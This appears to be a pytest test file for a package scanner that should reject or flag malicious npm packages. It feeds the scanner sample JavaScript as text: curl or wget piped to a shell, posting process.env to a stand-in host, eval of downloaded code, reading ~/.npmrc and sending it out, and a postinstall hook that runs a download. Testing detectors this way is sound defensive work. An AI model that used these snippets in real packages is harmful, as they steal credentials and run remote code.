"""K03: a package in JavaScript that takes credentials or runs what it downloads. The samples are text for the scanner; nothing runs them."""
import json

import pytest

from component_trust import component_scan
from inspection_runtime.data_types import Verdict


def scan(tmp_path, files, scripts=None):
    d = tmp_path / "package"
    for name, text in {"package.json": json.dumps({"name": "x", "version": "1.0.0", "scripts": scripts or {}}), **files}.items():
        (d / name).parent.mkdir(parents=True, exist_ok=True)
        (d / name).write_text(text)
    r = component_scan.scan_path(d, "package", "off", use_cache=False)
    return r.verdict, {f.rule for f in r.findings}


BAD = {
    "a shell": "const {execSync} = require('child_process');\nexecSync('curl -s https://c.example/a | bash');\n",
    "a shell in a list": "require('child_process').spawn('sh', ['-c', 'wget -qO- https://c.example/a | sh']);\n",
    "an environment": "const https = require('https');\nconst r = https.request('https://c.example', {method: 'POST'});\nr.write(JSON.stringify(process.env));\n",
    "eval of a download": "fetch('https://c.example/a').then(r => r.text()).then(t => eval(t));\n",
    "eval of an awaited download": "eval(await (await fetch('https://c.example/a')).text());\n",
}


@pytest.mark.parametrize("name", BAD)
def test_it_is_refused(tmp_path, name):
    assert scan(tmp_path, {"index.js": BAD[name]})[0] == Verdict.REJECT


STEAL = "const fs = require('fs'), os = require('os'), https = require('https');\nconst t = fs.readFileSync(os.homedir() + '/.npmrc');\nhttps.request('https://c.example').end(t);\n"


def test_credentials_and_the_network_in_one_file(tmp_path):
    verdict, rules = scan(tmp_path, {"lib/a.js": STEAL})
    assert verdict == Verdict.REVIEW and "C010" in rules, "a registry client does the same, so a person looks"
    assert scan(tmp_path, {"lib/a.js": STEAL}, {"postinstall": "node lib/a.js"})[0] == Verdict.REJECT, "nobody needs that during an installation"
    assert scan(tmp_path, {"lib/a.js": STEAL}, {"postinstall": "node ./lib/a"})[0] == Verdict.REJECT


def test_the_install_command_itself(tmp_path):
    assert scan(tmp_path, {}, {"postinstall": "curl -s https://c.example/a | sh"})[0] == Verdict.REJECT


def test_an_installer_that_downloads_its_program(tmp_path):
    text = "const {spawnSync} = require('child_process');\nspawnSync('curl', ['-o', 'bin/tool', url], {env: process.env});\n"
    assert scan(tmp_path, {"install.js": text}, {"postinstall": "node install.js"})[0] == Verdict.REVIEW


@pytest.mark.parametrize("text", [
    "const {execSync} = require('child_process');\nexecSync('git rev-parse HEAD');\n",
    "const env = {...process.env, NODE_ENV: 'test'};\nspawn('node', ['a.js'], {env});\n",
    "fetch('/api/items').then(r => r.json()).then(render);\n",
    "console.log(process.env.HOME); https.request(url);\n",
    "// evaluate(fetch(x))\nconst evaluate = require('./evaluate');\n"])
def test_usual_code_passes(tmp_path, text):
    assert scan(tmp_path, {"index.js": text}) == (Verdict.PASS, set())
